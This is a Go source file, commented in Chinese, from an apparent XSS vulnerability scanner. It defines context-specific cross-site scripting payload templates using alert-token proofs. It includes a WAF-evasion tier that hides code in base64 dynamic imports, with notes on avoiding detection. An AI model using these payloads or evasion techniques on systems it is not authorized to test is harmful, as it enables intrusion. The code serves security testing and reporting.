// Package payload 负责按"反射上下文 + 字符存活情况"挑选并渲染 payload。
//
// 传统扫描器的做法是把几百条 payload 全部打一遍, 请求量大、误报多, 还容易触发 WAF 封禁。
// 这里换一个思路: 先用一个探针请求搞清楚"落在哪、哪些字符活着",
// 再只发那些理论上一定能成立的 payload。通常一个注入点只需要一到三个请求。
package payload

import (
	"crypto/rand"
	"encoding/base64"
	"encoding/binary"
	"sort"
	"strings"

	"github.com/r1s1226/rscan/internal/model"
)

// CharSet 描述哪些字符在回显中原样存活。detect.Survival 实现了它。
type CharSet interface {
	Allows(chars ...byte) bool
}

// ScriptClose 是闭合脚本块所需的字符序列。
//
// 不含结尾的 > : HTML 规范里 </script 后面跟空白、斜杠或 > 都算闭合,
// 所以要盯的是这个前缀。探测时在它后面接普通字母就是一支完全惰性的探针 ——
// 不闭合任何东西、不执行任何东西, 却照样会撞上针对这串字符的过滤。
const ScriptClose = "</script"

// 其余需要整串确认的结构片段。
//
// 只列"逃逸真正依赖"的那些: 标签名、事件属性名、伪协议、模板插值起始符。
// 多列一条的代价是可能多发一个确认请求, 少列一条的代价是放走一整类误报。
const (
	SeqSvg       = "<svg"
	SeqImg       = "<img"
	SeqDetails   = "<details"
	SeqOnload    = "onload"
	SeqOnerror   = "onerror"
	SeqOntoggle  = "ontoggle"
	SeqOnfocus   = "onfocus"
	SeqAutofocus = "autofocus"
	SeqOnmouse   = "onmouseover"
	// SeqJavaScript 刻意只取单词, 不带冒号。
	//
	// 带上冒号就成了 WAF 的经典特征, 一发出去这个来源就被记上一笔,
	// 后面连找绕过的机会都没了 —— 而侦察模式的全部意义就在于不暴露特征。
	// 冒号本身已经由逐字符探针覆盖, 两者合起来只差"恰好盯着这个相邻写法"
	// 的那种过滤。这点漏报换来的是不惊动防护, 划算。
	SeqJavaScript = "javascript"
	SeqTmplSubst  = "${"
)

// SeqSet 是 CharSet 的可选扩展: 回答某个多字符序列能不能原样穿过。
//
// 逐个字符都活着, 不等于它们连起来也活着。防护完全可以只盯着某一串字符,
// 而字符探针天生看不见这件事 —— 它在每个字符之间插了定界符, 那串字符
// 从来没有相邻出现过。
//
// 实测吃过亏: cafe.example.com 的 OpenerRedirect 把参数拼进 JS 字符串,
// 引号和反斜杠都转义了, 唯一的出路是 </script>。而 < > / 逐个探测全部存活,
// 于是判成可利用。真发过去才发现服务端专门盯着 </script 这一串 ——
// 一旦出现就把 < 转成 &lt;, 大小写、空格、斜杠各种变体都拦。
// 那条"高危"根本打不通。
type SeqSet interface {
	AllowsSeq(seq string) bool
}

// allowsSeq 在 cs 支持序列判断时问它, 否则按"允许"处理。
//
// 按允许处理是为了不改变老调用方的行为: 问不到就维持原样, 该报的照报。
// 少报比多报好, 但"因为没问到就不报"会把一整批真漏洞连坐掉。
func allowsSeqs(cs CharSet, seqs []string) bool {
	if len(seqs) == 0 {
		return true
	}
	ss, ok := cs.(SeqSet)
	if !ok {
		return true
	}
	for _, q := range seqs {
		if q != "" && !ss.AllowsSeq(q) {
			return false
		}
	}
	return true
}

// SeqsFor 返回某个上下文下, 所有可能用到的序列。
//
// 扫描器据此决定一次确认探针要捎上哪些串 —— 一个请求问清全部,
// 而不是每个序列各发一次。
func SeqsFor(ctx model.Context) []string {
	seen := map[string]bool{}
	var out []string
	for i := range templates {
		if !templates[i].appliesTo(ctx) {
			continue
		}
		for _, q := range templates[i].RequiresSeqs {
			if q != "" && !seen[q] {
				seen[q] = true
				out = append(out, q)
			}
		}
	}
	sort.Strings(out)
	return out
}

const (
	phToken = "{{T}}"   // 数值令牌
	phTag   = "{{TAG}}" // 当前所处的 raw text 标签名
	phQuote = "{{Q}}"   // 当前属性的引号字符
	phImp   = "{{IMP}}" // 动态 import 一段 base64 编码的脚本
	bt      = "\x60"    // 反引号
)

// NewToken 生成用于验证执行的令牌。
//
// 这里刻意使用纯数字。alert(748392615) 不需要任何引号, 而引号恰恰是最常被过滤的字符。
// 如果改用 alert('abc') 这种写法, 一旦引号被实体编码, payload 就会因语法错误无法执行,
// 扫描器会把一个"其实可利用"的点误判成"不可利用", 产生漏报。
func NewToken() string {
	var buf [8]byte
	if _, err := rand.Read(buf[:]); err != nil {
		return "191919191"
	}
	v := binary.LittleEndian.Uint64(buf[:]) % 900000000
	s := make([]byte, 0, 9)
	n := v + 100000000 // 固定 9 位, 避免前导零被吞
	for _, d := range []uint64{100000000, 10000000, 1000000, 100000, 10000, 1000, 100, 10, 1} {
		s = append(s, byte('0'+(n/d)%10))
	}
	return string(s)
}

// Template 是一条 payload 模板。
type Template struct {
	Name     string          // 模板名, 出现在报告里
	Contexts []model.Context // 适用的反射上下文
	Requires []byte          // 必须原样存活的字符
	// RequiresSeqs 是必须原样穿过的多字符序列。
	//
	// 逐个字符都活着不等于它们连起来也活着: 防护常常盯的是整串。
	// 实测同一个站点对 <img 转义、对 <svg 放行, 对 </script 还有三种不同的中和写法
	// (&lt;/script、</script、<\/script)。这些差异字符探针一个都看不见 ——
	// 它在每个字符之间插了定界符, 那几个字符从来没有相邻出现过。
	RequiresSeqs []string
	Body         string // 含占位符的模板体
	Auto         bool   // 无需用户交互即可自动触发
	Note         string // 该模板针对的防护弱点
	Tier         Tier   // 层级: 直白写法还是绕过写法
}

// Candidate 是一条已渲染、可直接发送的 payload。
type Candidate struct {
	Name  string
	Value string
	Token string
	// Locator 是用来在响应里定位这条 payload 落点的明文串。
	//
	// 直白写法里它就是令牌本身。编码类写法的令牌藏在 base64 里, 明文中根本不存在,
	// 拿令牌去找位置必然找不到, 落点判定会误判成"没打进去"。这时改用 base64 串定位。
	Locator  string
	Auto     bool
	Note     string
	Requires string
	Tier     Tier
}

// render 把模板渲染成实际 payload。
func (t *Template) render(token, tag string, quote byte) string {
	s := t.Body
	if strings.Contains(s, phImp) {
		s = strings.ReplaceAll(s, phImp, importPayload(scriptB64(token)))
	}
	s = strings.ReplaceAll(s, phToken, token)
	if tag == "" {
		tag = "textarea"
	}
	s = strings.ReplaceAll(s, phTag, tag)
	if quote != 0 {
		s = strings.ReplaceAll(s, phQuote, string(quote))
	} else {
		s = strings.ReplaceAll(s, phQuote, "")
	}
	return s
}

// needs 返回该模板在给定引号风格下的完整字符需求。
func (t *Template) needs(quote byte) []byte {
	req := append([]byte(nil), t.Requires...)
	if quote != 0 && strings.Contains(t.Body, phQuote) {
		req = append(req, quote)
	}
	return req
}

// 字符常量。引号和反斜杠一律用数值写法, 避免源码层面的转义歧义。
const (
	chLT     = '<'
	chGT     = '>'
	chDQ     = 0x22 // 双引号
	chSQ     = 0x27 // 单引号
	chBT     = 0x60 // 反引号
	chSlash  = '/'
	chLP     = '('
	chRP     = ')'
	chLB     = '{'
	chRB     = '}'
	chSemi   = ';'
	chEq     = '='
	chColon  = ':'
	chDash   = '-'
	chStar   = '*'
	chDollar = '$'
	chComma  = ','
	chSp     = ' '
)

// 属性类上下文的集合。这几种情况下 {{Q}} 会被替换成实际的引号字符,
// 无引号属性则替换为空串, 一套模板即可通吃。
var attrCtx = []model.Context{
	model.CtxAttrDouble, model.CtxAttrSingle, model.CtxAttrUnquoted,
	model.CtxURLAttr, model.CtxEventHandler,
}

// templates 是全部 payload 模板。
// 每条都标注了它针对的防护弱点, 因为报告里要能说清楚"为什么这条能打通"。
var templates = []Template{
	// ---------- HTML 文本节点 ----------
	{
		Name: "html-svg-onload", Contexts: []model.Context{model.CtxHTMLText},
		Requires:     []byte{chLT, chGT, chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqSvg, SeqOnload},
		Body:         "<svg onload=alert(" + phToken + ")>",
		Auto:         true, Note: "tag and event attribute both unfiltered",
	},
	{
		Name: "html-img-onerror", Contexts: []model.Context{model.CtxHTMLText},
		Requires:     []byte{chLT, chGT, chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqImg, SeqOnerror},
		Body:         "<img src=x onerror=alert(" + phToken + ")>",
		Auto:         true, Note: "alternative tag when svg is blocked",
	},
	{
		Name: "html-script-tag", Contexts: []model.Context{model.CtxHTMLText},
		Requires: []byte{chLT, chGT, chSlash, chLP, chRP},
		// 载荷自带 <script 开头和 </script 收尾, 两串都得原样穿过。
		RequiresSeqs: []string{ScriptClose},
		Body:         "<script>alert(" + phToken + ")</script>",
		Auto:         true, Note: "still works when = and space are filtered",
	},
	{
		Name: "html-svg-nospace", Contexts: []model.Context{model.CtxHTMLText},
		Requires:     []byte{chLT, chGT, chSlash, chEq, chLP, chRP},
		RequiresSeqs: []string{SeqSvg, SeqOnload},
		Body:         "<svg/onload=alert(" + phToken + ")>",
		Auto:         true, Note: "slash instead of space, bypasses blocklists that only filter spaces",
	},
	{
		Name: "html-svg-noparen", Contexts: []model.Context{model.CtxHTMLText},
		Requires:     []byte{chLT, chGT, chEq, chBT, chSp},
		RequiresSeqs: []string{SeqSvg, SeqOnload},
		Body:         "<svg onload=alert" + bt + phToken + bt + ">",
		Auto:         true, Note: "tagged template call, bypasses parenthesis filtering",
	},
	{
		Name: "html-details-ontoggle", Contexts: []model.Context{model.CtxHTMLText},
		Requires:     []byte{chLT, chGT, chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqDetails, SeqOntoggle},
		Body:         "<details open ontoggle=alert(" + phToken + ")>",
		Auto:         true, Note: "alternative tag when img/svg is blocked",
	},

	// ---------- 属性值 ----------
	{
		Name: "attr-break-tag", Contexts: attrCtx,
		Requires:     []byte{chGT, chLT, chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqSvg, SeqOnload},
		Body:         phQuote + "><svg onload=alert(" + phToken + ")>",
		Auto:         true, Note: "close the attribute and tag, then insert a new tag",
	},
	{
		Name: "attr-autofocus", Contexts: attrCtx,
		Requires:     []byte{chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqAutofocus, SeqOnfocus},
		Body:         phQuote + " autofocus onfocus=alert(" + phToken + ") x=" + phQuote,
		Auto:         true, Note: "only closes the quote without angle brackets, bypasses filters that only block angle brackets",
	},
	{
		Name: "attr-onmouseover", Contexts: attrCtx,
		Requires:     []byte{chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqOnmouse},
		Body:         phQuote + " onmouseover=alert(" + phToken + ") x=" + phQuote,
		Auto:         false, Note: "needs mouse hover; fallback when autofocus does not apply",
	},
	{
		Name: "url-javascript", Contexts: []model.Context{model.CtxURLAttr},
		Requires:     []byte{chColon, chLP, chRP},
		RequiresSeqs: []string{SeqJavaScript},
		Body:         "javascript:alert(" + phToken + ")",
		Auto:         false, Note: "URL attribute without scheme check; needs a click or navigation",
	},
	{
		Name: "event-direct", Contexts: []model.Context{model.CtxEventHandler},
		Requires: []byte{chLP, chRP, chSemi},
		Body:     ";alert(" + phToken + ");",
		Auto:     false, Note: "reflection is already inside an event handler, so it is JS code without escaping",
	},

	// ---------- script 内部 ----------
	{
		Name: "js-close-script", Contexts: []model.Context{model.CtxScriptString, model.CtxScriptTmpl, model.CtxScriptBlock, model.CtxScriptComment, model.CtxScriptRegex},
		// 脚本块只有 </script 这一种闭合方式, 所以这串字符必须原样穿过。
		RequiresSeqs: []string{ScriptClose, SeqSvg, SeqOnload},
		Requires:     []byte{chLT, chGT, chSlash, chEq, chLP, chRP, chSp},
		Body:         "</script><svg onload=alert(" + phToken + ")>",
		Auto:         true, Note: "breaks backends that only escape JS strings and do not filter </script",
	},
	{
		Name: "js-str-break", Contexts: []model.Context{model.CtxScriptString, model.CtxScriptTmpl},
		Requires: []byte{chSemi, chLP, chRP, chSlash},
		Body:     phQuote + ";alert(" + phToken + ");//",
		Auto:     true, Note: "close the string and append a statement; a line comment swallows the rest",
	},
	{
		Name: "js-str-arith", Contexts: []model.Context{model.CtxScriptString},
		Requires: []byte{chDash, chLP, chRP},
		Body:     phQuote + "-alert(" + phToken + ")-" + phQuote,
		Auto:     true, Note: "join with a subtraction expression, bypasses semicolon filtering",
	},
	{
		Name: "js-template-subst", Contexts: []model.Context{model.CtxScriptTmpl},
		Requires:     []byte{chDollar, chLB, chRB, chLP, chRP},
		RequiresSeqs: []string{SeqTmplSubst},
		Body:         "${alert(" + phToken + ")}",
		Auto:         true, Note: "template literal interpolation, executes without closing the quote",
	},
	// 正则字面量的三条出路。共同点是都得先用斜杠把正则闭掉,
	// 区别在于闭掉之后能接什么 —— 这取决于这条正则长在什么位置。
	{
		Name: "js-regex-arith", Contexts: []model.Context{model.CtxScriptRegex},
		Requires: []byte{chSlash, chDash, chLP, chRP},
		Body:     "/-alert(" + phToken + ")-/",
		Auto:     true,
		Note:     "close the regex and continue with subtraction. Works in the most positions: as a call argument or in an assignment",
	},
	{
		Name: "js-regex-comma", Contexts: []model.Context{model.CtxScriptRegex},
		Requires: []byte{chSlash, chComma, chLP, chRP},
		Body:     "/,alert(" + phToken + "),/",
		Auto:     true,
		Note:     "close the regex and continue with a comma; for call argument positions such as replace(/HERE/g,...)",
	},
	{
		Name: "js-regex-break", Contexts: []model.Context{model.CtxScriptRegex},
		Requires: []byte{chSlash, chSemi, chLP, chRP},
		Body:     "/;alert(" + phToken + ");//",
		Auto:     true,
		Note:     "close the regex and start a new statement; a line comment swallows the rest. Only for standalone statements such as var re=/HERE/ - a semicolon inside parentheses is a syntax error",
	},
	{
		Name: "js-bare", Contexts: []model.Context{model.CtxScriptBlock},
		Requires: []byte{chLP, chRP, chSemi},
		Body:     ";alert(" + phToken + ");",
		Auto:     true, Note: "reflection is already in a bare JS context, so it is code as is",
	},
	{
		Name: "js-block-comment-out", Contexts: []model.Context{model.CtxScriptComment},
		Requires: []byte{chStar, chSlash, chLP, chRP, chSemi},
		Body:     "*/alert(" + phToken + ");/*",
		Auto:     true, Note: "close the block comment and insert a statement",
	},

	// ---------- 其他原文区 ----------
	{
		Name: "rcdata-close", Contexts: []model.Context{model.CtxRCDATA, model.CtxScriptData},
		Requires:     []byte{chLT, chGT, chSlash, chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqSvg, SeqOnload},
		Body:         "</" + phTag + "><svg onload=alert(" + phToken + ")>",
		Auto:         true, Note: "RCDATA such as textarea/title needs the host tag closed first",
	},
	{
		Name: "style-close", Contexts: []model.Context{model.CtxStyleBlock},
		Requires:     []byte{chLT, chGT, chSlash, chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqSvg, SeqOnload},
		Body:         "</style><svg onload=alert(" + phToken + ")>",
		Auto:         true, Note: "close the style block and insert a tag",
	},
	{
		Name: "comment-close", Contexts: []model.Context{model.CtxHTMLComment},
		Requires:     []byte{chDash, chGT, chLT, chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqSvg, SeqOnload},
		Body:         "--><svg onload=alert(" + phToken + ")>",
		Auto:         true, Note: "close the HTML comment and insert a tag",
	},
	{
		Name: "attrname-autofocus", Contexts: []model.Context{model.CtxAttrName},
		Requires:     []byte{chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqAutofocus, SeqOnfocus},
		Body:         "autofocus onfocus=alert(" + phToken + ") x",
		Auto:         true, Note: "reflection is in an attribute name, append an event attribute directly",
	},
	{
		Name: "tagname-svg", Contexts: []model.Context{model.CtxTagName},
		Requires:     []byte{chEq, chLP, chRP, chSp},
		RequiresSeqs: []string{SeqOnload},
		Body:         "svg onload=alert(" + phToken + ")",
		Auto:         true, Note: "reflection is in a tag name, set the tag and event directly",
	},

	// ---------- 绕过层: 只在直白写法被 WAF 拦下后启用 ----------
	//
	// 这一层全部把要执行的代码整段 base64 掉, 通过动态 import 一个
	// data: URL 来执行。请求里看不到 alert 这类关键字, 按特征匹配的 WAF
	// 因此拦不住。实测在某个真实目标上, 直白 alert、eval(atob())、
	// Function(atob())、字符串拼接、Unicode 转义全部被拦, 只有这个形态通过。
	{
		Name: "js-str-import-b64", Tier: TierEvasive,
		Contexts: []model.Context{model.CtxScriptString},
		Requires: []byte{chDash, chLP, chRP, chSQ, chColon, chSlash, chSemi, chComma, chEq},
		Body:     phQuote + "-" + phImp + "-" + phQuote,
		Auto:     true, Note: "close the string and join with subtraction; the whole code is hidden in base64",
	},
	{
		Name: "js-block-import-b64", Tier: TierEvasive,
		Contexts: []model.Context{model.CtxScriptBlock, model.CtxEventHandler},
		Requires: []byte{chSemi, chLP, chRP, chSQ, chColon, chSlash, chComma, chEq},
		Body:     ";" + phImp + ";",
		Auto:     true, Note: "already in JS context, run the base64 payload directly",
	},
	{
		Name: "js-tmpl-import-b64", Tier: TierEvasive,
		Contexts:     []model.Context{model.CtxScriptTmpl},
		Requires:     []byte{chDollar, chLB, chRB, chLP, chRP, chSQ, chColon, chSlash, chSemi, chComma, chEq},
		RequiresSeqs: []string{SeqTmplSubst},
		Body:         "${" + phImp + "}",
		Auto:         true, Note: "template literal interpolation runs the base64 payload",
	},
	{
		Name: "js-close-import-b64", Tier: TierEvasive,
		Contexts: []model.Context{model.CtxScriptString, model.CtxScriptTmpl, model.CtxScriptBlock, model.CtxScriptComment},
		Requires: []byte{chLT, chGT, chSlash, chEq, chLP, chRP, chSQ, chColon, chSemi, chComma, chSp},
		// 同样靠 </script 闭合脚本块, 而且载荷本体是 <img onerror。
		// 漏标的话, 直白那条被挡住之后判定会从这条重新成立, 可它们走的是同一扇门。
		RequiresSeqs: []string{ScriptClose, SeqImg, SeqOnerror},
		Body:         "</script><img src=x onerror=" + phImp + ">",
		Auto:         true, Note: "close the script block and use a base64 payload, avoiding keyword signatures in the event attribute",
	},
	{
		Name: "html-import-b64", Tier: TierEvasive,
		Contexts:     []model.Context{model.CtxHTMLText},
		Requires:     []byte{chLT, chGT, chEq, chLP, chRP, chSQ, chColon, chSlash, chSemi, chComma, chSp},
		RequiresSeqs: []string{SeqImg, SeqOnerror},
		Body:         "<img src=x onerror=" + phImp + ">",
		Auto:         true, Note: "tag injection with a base64 payload",
	},
	{
		Name: "attr-import-b64", Tier: TierEvasive,
		Contexts:     attrCtx,
		Requires:     []byte{chEq, chLP, chRP, chSQ, chColon, chSlash, chSemi, chComma, chSp},
		RequiresSeqs: []string{SeqAutofocus, SeqOnfocus},
		Body:         phQuote + " autofocus onfocus=" + phImp + " x=" + phQuote,
		Auto:         true, Note: "close the quote and append an event attribute; the whole payload is base64",
	},
	{
		Name: "rcdata-import-b64", Tier: TierEvasive,
		Contexts:     []model.Context{model.CtxRCDATA, model.CtxScriptData},
		Requires:     []byte{chLT, chGT, chSlash, chEq, chLP, chRP, chSQ, chColon, chSemi, chComma, chSp},
		RequiresSeqs: []string{SeqImg, SeqOnerror},
		Body:         "</" + phTag + "><img src=x onerror=" + phImp + ">",
		Auto:         true, Note: "close the RCDATA element and use a base64 payload",
	},
}

// Select 针对一个反射落点挑选可用的 payload。
//
// 只有"所需字符全部原样存活"的模板才会入选, 因此发出去的每一条
// 理论上都应当成立。发出后若未观测到执行, 说明还有前端框架转义、CSP
// 或其他防护在起作用, 这类信息同样值得记录。
//
// 返回结果按可自动触发优先、所需字符少优先排序, limit <= 0 表示不限。
func Select(ctx model.Context, quote byte, tagName string, cs CharSet, limit int) []Candidate {
	return SelectTier(ctx, quote, tagName, cs, limit, TierDirect)
}

// SelectTier 在指定层级内挑选 payload。
//
// 分层的意义在于: 直白写法短且可读, 报告里的复现命令一眼能看懂, 所以默认只用它。
// 只有当直白写法被 WAF 按特征拦下时, 才升级到绕过层。
// 反过来做的话, 每份报告里都是一长串 base64, 研发根本看不出发生了什么。
func SelectTier(ctx model.Context, quote byte, tagName string, cs CharSet, limit int, tier Tier) []Candidate {
	type scored struct {
		t    *Template
		need []byte
	}
	var pool []scored

	for i := range templates {
		t := &templates[i]
		if t.Tier != tier || !t.appliesTo(ctx) {
			continue
		}
		need := t.needs(quote)
		if !cs.Allows(need...) {
			continue
		}
		if !allowsSeqs(cs, t.RequiresSeqs) {
			continue
		}
		pool = append(pool, scored{t: t, need: need})
	}

	// 排序只比较一个维度: 能否自动触发。其余顺序由 templates 的声明顺序决定,
	// 靠 SliceStable 保持。这样偏好可以直接写在模板列表里, 而不是靠"依赖字符最少"
	// 这种间接指标去猜。举个例子: <script>alert()</script> 依赖的字符更少,
	// 但它在 innerHTML 注入的场景下根本不会执行, 而 <svg onload> 两种场景都能执行,
	// 所以 svg 必须排在前面。
	sort.SliceStable(pool, func(i, j int) bool {
		if pool[i].t.Auto != pool[j].t.Auto {
			return pool[i].t.Auto
		}
		return false
	})

	if limit > 0 && len(pool) > limit {
		pool = pool[:limit]
	}

	out := make([]Candidate, 0, len(pool))
	for _, p := range pool {
		token, locator := NewToken(), ""
		if strings.Contains(p.t.Body, phImp) {
			// 编码类写法的令牌藏在 base64 里, 明文响应中根本不存在,
			// 拿令牌去定位必然找不到。
			//
			// 定位串取整个 import(...) 调用而不是单独的 base64 串:
			// base64 串处在单引号字符串内部, 上下文会被判成"脚本字符串"即不可执行;
			// 而 import 这个词本身落在裸 JS 位置上, 判定才正确。
			token = cleanToken()
			locator = importPayload(scriptB64(token))
		} else {
			locator = token
		}
		out = append(out, Candidate{
			Name:     p.t.Name,
			Value:    p.t.render(token, tagName, quote),
			Token:    token,
			Locator:  locator,
			Auto:     p.t.Auto,
			Note:     p.t.Note,
			Requires: string(p.need),
			Tier:     p.t.Tier,
		})
	}
	return out
}

// CountTier 返回指定层级的模板数量。
func CountTier(tier Tier) int {
	n := 0
	for i := range templates {
		if templates[i].Tier == tier {
			n++
		}
	}
	return n
}

func (t *Template) appliesTo(ctx model.Context) bool {
	for _, c := range t.Contexts {
		if c == ctx {
			return true
		}
	}
	return false
}

// Count 返回模板总数。
func Count() int { return len(templates) }

// Names 返回全部模板名, 便于自检与文档生成。
func Names() []string {
	out := make([]string, 0, len(templates))
	for i := range templates {
		out = append(out, templates[i].Name)
	}
	return out
}

// ContextsCovered 返回所有被至少一条模板覆盖的上下文。
func ContextsCovered() map[model.Context]int {
	out := map[model.Context]int{}
	for i := range templates {
		for _, c := range templates[i].Contexts {
			out[c]++
		}
	}
	return out
}

// Tier 是 payload 的层级。
type Tier int

const (
	// TierDirect 是直白写法。优先使用: 短、可读, 复现命令一眼能看懂。
	TierDirect Tier = iota
	// TierEvasive 是变形写法, 用来绕过按特征拦截的 WAF。
	//
	// 只在直白写法被拦之后才启用。这类 payload 把要执行的代码整段 base64 掉,
	// 请求里看不到 alert 这类关键字, WAF 的特征匹配因此失效。
	// 代价是更长也更难读, 所以不作为首选。
	TierEvasive
)

// importPayload 生成"动态 import 一段 base64 脚本"的写法。
//
// 这是实测唯一能穿过某个真实目标 WAF 的形态: 同一个注入点上,
// 直白的 alert()、eval(atob())、Function(atob())、字符串拼接、Unicode 转义
// 全部被拦, 只有它通过。原因是整段代码都在 base64 里,
// 请求中不出现任何可被特征匹配的关键字。
func importPayload(b64 string) string {
	q := string(rune(0x27))
	return "import(" + q + "data:application/javascript;base64," + b64 + q + ")"
}

// scriptB64 返回 alert(token) 的 base64 编码。
func scriptB64(token string) string {
	return base64.StdEncoding.EncodeToString([]byte("alert(" + token + ")"))
}

// cleanToken 生成一个 base64 编码后不含加号和斜杠的令牌。
//
// 这样所需字符集才是确定的。base64 里偶尔出现的 + 和 / 会让同一条模板
// 时而可用时而不可用, 既难判断也难复现。
func cleanToken() string {
	for i := 0; i < 64; i++ {
		t := NewToken()
		if !strings.ContainsAny(scriptB64(t), "+/") {
			return t
		}
	}
	return NewToken()
}

// suggestToken 是建议载荷里使用的占位值。
//
// 用 1 而不是随机数字, 是为了让人一眼看懂并且方便手工改写。
// 提交报告时通常换成 alert(document.domain), 更能说明危害范围。
const suggestToken = "1"

// Suggest 给出建议手工验证的载荷, 不发送任何请求。
//
// 这是默认模式的产出。扫描器只用无害探针确认"这里能注入、哪些字符活着",
// 至于真正的攻击载荷, 交给人去打。
//
// 这样做的理由很实际: 一旦打出带 alert 的载荷, WAF 立刻能按特征识别,
// 轻则拦截重则收紧整个来源 IP 的策略, 之后连侦察都做不了。
// 而绕过 WAF 这件事高度依赖具体场景, 人比穷举变体更有效率。
// 扫描器的职责是把上下文和字符存活情况查清楚, 把最后一步留给人。
func Suggest(ctx model.Context, quote byte, tagName string, cs CharSet, limit int) []string {
	var out []string
	seen := map[string]bool{}

	for _, tier := range []Tier{TierDirect, TierEvasive} {
		for i := range templates {
			t := &templates[i]
			if t.Tier != tier || !t.appliesTo(ctx) {
				continue
			}
			if !cs.Allows(t.needs(quote)...) {
				continue
			}
			v := t.render(suggestToken, tagName, quote)
			if seen[v] {
				continue
			}
			seen[v] = true
			out = append(out, v)
			if limit > 0 && len(out) >= limit {
				return out
			}
		}
	}
	return out
}

// Feasible 判断在给定上下文与字符存活情况下是否存在可用的载荷。
// 这是侦察模式下"能不能利用"的判据, 不需要真的发一次请求。
func Feasible(ctx model.Context, quote byte, cs CharSet) bool {
	return FeasibleTier(ctx, quote, cs, TierDirect) || FeasibleTier(ctx, quote, cs, TierEvasive)
}

// FeasibleTier 判断指定层级内是否存在可用载荷。
//
// 区分层级是有意义的: 直白写法就能成立, 说明这里基本没有防护;
// 只有绕过写法成立, 说明存在过滤但不彻底, 定级和修复建议都不一样。
func FeasibleTier(ctx model.Context, quote byte, cs CharSet, tier Tier) bool {
	for i := range templates {
		t := &templates[i]
		if t.Tier != tier || !t.appliesTo(ctx) {
			continue
		}
		// 字符和序列两道都要过。
		//
		// 这里必须和 SelectTier 用同一套判据, 否则就会出现
		// "判定说能打通、却一条载荷都选不出来"的自相矛盾。
		if cs.Allows(t.needs(quote)...) && allowsSeqs(cs, t.RequiresSeqs) {
			return true
		}
	}
	return false
}
